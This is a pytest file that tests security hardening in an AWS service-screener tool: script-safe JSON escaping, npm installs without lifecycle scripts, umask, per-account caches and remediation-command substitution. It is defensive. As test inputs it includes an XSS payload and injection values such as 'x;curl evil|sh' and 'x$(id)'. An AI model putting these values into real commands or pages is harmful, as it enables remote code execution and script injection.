"""
Report output and launcher hardening (Security Agent MEDIUM findings):

- f-63014bd9: the skill launchers resolved the repository from the current
  directory before their own location.
- f-df6d92d6: custom pages (TA, COH) and the TA cache were shared across the
  accounts of one run.
- f-0a9a975c: scan JSON embedded in inline <script> could close the element.
- f-7da7b055: the report build ran `npm install` with lifecycle scripts.
- f-c096ce4d: resource names with shell metacharacters were substituted into
  copy-and-run remediation commands.
- f-526b5e2f: scan artifacts inherited a permissive umask.
"""
import json
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
SCRIPTS = ROOT / 'skills' / 'aws-service-screener' / 'scripts'
sys.path.insert(0, str(ROOT))
if str(SCRIPTS) not in sys.path:
    sys.path.insert(0, str(SCRIPTS))

from utils.Config import Config  # noqa: E402
from utils.HtmlEscape import script_safe_json  # noqa: E402
from utils import RemediationResolver  # noqa: E402
from utils.CustomPage.CustomPage import CustomPage  # noqa: E402
from utils.CustomPage.Pages.TA.TA import TA  # noqa: E402
import _repository  # noqa: E402


def _fake_repository(path):
    (path / 'utils').mkdir(parents=True)
    (path / 'frameworks' / 'WA').mkdir(parents=True)
    (path / 'main.py').write_text('raise SystemExit("untrusted")\n', encoding='utf-8')
    (path / 'utils' / 'WAReview.py').write_text('', encoding='utf-8')
    (path / 'frameworks' / 'WA' / 'catalog.json').write_text('{}', encoding='utf-8')


def test_launcher_ignores_a_repository_in_the_current_directory(tmp_path, monkeypatch):
    planted = tmp_path / 'planted'
    _fake_repository(planted)
    monkeypatch.chdir(planted)
    monkeypatch.delenv('SERVICE_SCREENER_REPOSITORY', raising=False)
    found = _repository.find_repository_root(SCRIPTS / 'run_scan.py')
    assert found == ROOT


def test_script_safe_json_cannot_close_the_script_element():
    value = {'name': '</script><img src=x onerror=alert(1)>', 'amp': 'a&b', 'ls': '\u2028'}
    text = script_safe_json(value)
    assert '<' not in text and '>' not in text and '&' not in text
    assert json.loads(text) == value
    source = (ROOT / 'utils' / 'OutputGenerator.py').read_text(encoding='utf-8')
    assert 'window.__ACCOUNT_ID__ = {script_safe_json(str(self.account_id))}' in source
    assert ".replace('</script>', '<\\\\/script>')" not in source


def test_report_build_installs_the_lockfile_without_scripts():
    source = (ROOT / 'utils' / 'OutputGenerator.py').read_text(encoding='utf-8')
    assert "[npm_executable, 'ci', '--ignore-scripts']" in source
    assert "[npm_executable, 'install']" not in source


def test_remediation_values_with_shell_metacharacters_stay_placeholders():
    command = 'aws s3api put-bucket-versioning --bucket {ResourceName} --region {Region}'
    resolved, unresolved = RemediationResolver.resolve(command, 'Bucket::ok-bucket.1', region='cn-north-1')
    assert resolved == 'aws s3api put-bucket-versioning --bucket ok-bucket.1 --region cn-north-1'
    assert unresolved == []
    for name in ('x;curl evil|sh', 'x$(id)', 'x`id`', 'a b', "x'y", 'x\ny'):
        resolved, unresolved = RemediationResolver.resolve(command, 'Bucket::' + name, region='cn-north-1')
        assert '{ResourceName}' in resolved and unresolved == ['ResourceName'], name
        assert name not in resolved


def test_custom_pages_are_reset_per_account():
    CustomPage.Pages['Stale'] = ['object', 'builder']
    CustomPage.registrar.append('Stale')
    CustomPage.resetPages()
    assert CustomPage.Pages == {} and 'Stale' not in CustomPage.registrar
    main = (ROOT / 'main.py').read_text(encoding='utf-8')
    loop = main.index('for acctId, cred in rolesCred.items():')
    assert 'CustomPage.resetPages()' in main[loop:loop + 300]


def test_trusted_advisor_cache_is_keyed_on_the_scanned_account():
    previous = Config.get('stsInfo')
    try:
        Config.set('stsInfo', {'Account': '111122223333'})
        assert TA._accountId() == '111122223333'
        Config.set('stsInfo', {'Account': '222233334444'})
        assert TA._accountId() == '222233334444'
    finally:
        Config.set('stsInfo', previous)


def test_scan_artifacts_are_created_owner_only():
    main = (ROOT / 'main.py').read_text(encoding='utf-8')
    assert 'os.umask(0o077)' in main
    assert main.index('os.umask(0o077)') < main.index('_scan_lock.acquire()')


def test_report_pages_load_no_remote_scripts_or_styles():
    # D6 / Security Agent finding f-b2adadfc: vendored D3, no Google Fonts or ionicons CDN.
    modernize = (ROOT / 'utils/CustomPage/Pages/Modernize/ModernizePageBuilder.py').read_text(encoding='utf-8')
    assert 'd3js.org' not in modernize and 'unpkg.com' not in modernize
    header = (ROOT / 'templates/header.postcss.template.html').read_text(encoding='utf-8')
    assert 'fonts.googleapis.com' not in header and 'ionicframework' not in header
    vendored = ROOT / 'adminlte/aws/res/plugins/d3'
    for name in ('d3.min.js', 'd3-sankey.min.js', 'LICENSE.d3', 'LICENSE.d3-sankey'):
        assert (vendored / name).is_file(), name
    readme = (vendored / 'README.md').read_text(encoding='utf-8')
    assert 'd3@5.16.0' in readme and 'd3-sankey@0.7.1' in readme and readme.count('sha512-') == 2
